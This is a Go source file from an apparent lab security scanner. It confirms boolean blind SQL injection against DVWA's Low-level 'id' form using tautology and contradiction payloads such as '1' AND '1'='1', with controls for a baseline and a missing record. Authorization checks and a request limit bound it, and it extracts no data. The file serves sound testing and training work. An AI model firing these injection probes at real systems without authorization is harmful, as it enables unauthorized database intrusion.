package dvwasql

// RunBlindConfirmation tests only DVWA Low's fixed id input with two independent,
// non-extracting boolean predicate pairs and known/missing record controls.
// Response bodies, cookie values and submitted predicate text never leave memory.
import (
	"context"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"regexp"
	"strings"
	"time"
)

var blindExistsRE = regexp.MustCompile(`(?is)<pre\s*>\s*User ID exists in the database\.\s*</pre\s*>`)
var blindMissingRE = regexp.MustCompile(`(?is)<pre\s*>\s*User ID is MISSING from the database\.\s*</pre\s*>`)

func blindDecision(body string, status int) string {
	yes, no := blindExistsRE.MatchString(body), blindMissingRE.MatchString(body)
	switch {
	case yes && !no && status == http.StatusOK:
		return "exists"
	case no && !yes && status == http.StatusNotFound:
		return "missing"
	default:
		return "invalid"
	}
}

func RunBlindConfirmation(ctx context.Context, o Options) (ConfirmationResult, error) {
	r := ConfirmationResult{Status: "not_assessed", Authentication: "unverified", Assessment: "not_assessed", ExploitabilityAssessment: "not_assessed", MaxRequests: 11, Findings: []ConfirmationFinding{}, Rounds: []ConfirmationRound{}, Note: "Authorized DVWA Low only; two distinct read-only boolean predicate sets with independent baseline and missing-record controls. No database enumeration, extracted data, request payloads, bodies, or cookies in evidence."}
	if !o.Active || !o.Authorized {
		return r, errors.New("-active and -authorize-lab required")
	}
	root, err := approvedRoot(o.Target)
	if err != nil {
		return r, err
	}
	if o.Security != "low" {
		return r, errors.New("DVWA blind SQL confirmation supports only Low GET form")
	}
	if o.CookieEnv == "" {
		o.CookieEnv = "VULNORA_SESSION_COOKIE"
	}
	if !privateIdent.MatchString(o.CookieEnv) {
		return r, errors.New("invalid cookie environment variable name")
	}
	cookie := os.Getenv(o.CookieEnv)
	if err := safeCookie(cookie); err != nil {
		return r, err
	}
	for _, part := range strings.Split(cookie, ";") {
		kv := strings.SplitN(strings.TrimSpace(part), "=", 2)
		if kv[0] == "security" && (len(kv) != 2 || kv[1] != "low") {
			return r, errors.New("security cookie mismatch")
		}
	}
	if o.Timeout == 0 {
		o.Timeout = 5 * time.Second
	}
	if o.Timeout < time.Second || o.Timeout > 15*time.Second {
		return r, errors.New("timeout must be 1s..15s")
	}
	r.Target = root.String()
	r.SecurityLevel = "low"
	r.Endpoint = root.ResolveReference(&url.URL{Path: "vulnerabilities/sqli_blind/"}).String()
	r.Parameter = "id"
	client := &http.Client{Timeout: o.Timeout, CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse }, Transport: &http.Transport{Proxy: nil, DisableKeepAlives: true}}
	request := func(path string, values url.Values) (string, int, error) {
		if r.Requests >= r.MaxRequests {
			return "", 0, errors.New("blind SQL request budget exhausted")
		}
		target := root.ResolveReference(&url.URL{Path: path})
		target.RawQuery = values.Encode()
		req, e := http.NewRequestWithContext(ctx, http.MethodGet, target.String(), nil)
		if e != nil {
			return "", 0, e
		}
		req.Header.Set("Cookie", cookie)
		req.Header.Set("Accept", "text/html")
		response, e := client.Do(req)
		r.Requests++
		if e != nil {
			return "", 0, errors.New("blind SQL GET failed")
		}
		defer response.Body.Close()
		if response.StatusCode != http.StatusOK && response.StatusCode != http.StatusNotFound {
			return "", response.StatusCode, fmt.Errorf("unexpected status %d", response.StatusCode)
		}
		if !strings.Contains(strings.ToLower(response.Header.Get("Content-Type")), "text/html") {
			return "", response.StatusCode, errors.New("expected HTML")
		}
		b, e := io.ReadAll(io.LimitReader(response.Body, 256*1024+1))
		if e != nil || len(b) > 256*1024 {
			return "", response.StatusCode, errors.New("oversized or unreadable response")
		}
		if loginRe.Match(b) {
			return "", response.StatusCode, errors.New("login page returned")
		}
		return string(b), response.StatusCode, nil
	}
	securityCheck := func() error {
		page, code, e := request("security.php", nil)
		if e != nil {
			return e
		}
		if code != http.StatusOK || !strings.Contains(strings.ToLower(page), "logout.php") {
			return errors.New("DVWA session not authenticated")
		}
		match := securityRe.FindStringSubmatch(page)
		if len(match) < 2 || !strings.EqualFold(match[1], "low") {
			return errors.New("effective security level is not Low")
		}
		return nil
	}
	if e := securityCheck(); e != nil {
		r.Reason = "security preflight failed: " + e.Error()
		return r, nil
	}
	r.SecurityVerifiedBefore = true
	r.Authentication = "authenticated_verified"
	form, code, e := request("vulnerabilities/sqli_blind/", nil)
	if e != nil || code != http.StatusOK || !hasApprovedIDForm(form) || !strings.Contains(form, "SQL Injection (Blind)") {
		r.Reason = "approved DVWA Low blind SQL GET id form not verified"
		return r, nil
	}
	r.Assessment = "inconclusive"
	r.ExploitabilityAssessment = "inconclusive"
	tests := [][4]string{
		{"1", "1' AND '1'='1", "1' AND '1'='2", "99999"},
		{"1", "1' AND '2'='2", "1' AND '2'='3", "99999"},
	}
	allVerified := true
	for i, set := range tests {
		round := ConfirmationRound{Name: fmt.Sprintf("blind_predicate_%d", i+1), ControlNames: []string{"baseline", "truth", "falsity", "missing"}, HTTPStatuses: []int{}}
		decisions := []string{}
		for _, input := range set {
			body, status, e := request("vulnerabilities/sqli_blind/", url.Values{"id": {input}, "Submit": {"Submit"}})
			if e != nil {
				r.Reason = "blind SQL control failed: " + e.Error()
				return r, nil
			}
			round.HTTPStatuses = append(round.HTTPStatuses, status)
			decisions = append(decisions, blindDecision(body, status))
		}
		round.Verified = decisions[0] == "exists" && decisions[1] == "exists" && decisions[2] == "missing" && decisions[3] == "missing"
		allVerified = allVerified && round.Verified
		// No body digests or raw control values are exported for blind SQL.
		r.Rounds = append(r.Rounds, round)
	}
	if e := securityCheck(); e != nil {
		r.Reason = "security postflight failed: " + e.Error()
		return r, nil
	}
	r.SecurityVerifiedAfter = true
	r.Status = "completed"
	if allVerified {
		r.Assessment = "confirmed_lab_blind_boolean_sqli"
		r.ExploitabilityAssessment = "bounded_boolean_query_influence_demonstrated"
		r.Reason = "two distinct true/false SQL predicate pairs reproduced Low-level exists/missing responses with baseline and absent-ID controls, verified before and after under the same authenticated security level"
		r.Findings = append(r.Findings, ConfirmationFinding{Category: "Blind SQL injection", Status: "confirmed_in_approved_lab", AffectedEndpoint: r.Endpoint, Parameter: "id", Severity: "medium", Evidence: "two independent boolean predicate rounds plus known/missing ID controls, 8 read-only GET probes, each with expected semantic markers and status", Exploitability: r.ExploitabilityAssessment, ImpactScope: "bounded conditional record-existence control", Limitations: "No enumeration, extracted records, arbitrary database access, or business impact demonstrated", Remediation: "Use prepared statements with bound id parameters and strict type validation"})
	} else {
		r.Assessment = "not_demonstrated"
		r.ExploitabilityAssessment = "not_demonstrated"
		r.Reason = "blind SQL controls did not independently reproduce both semantic predicate relationships; no confirmed finding"
	}
	return r, nil
}
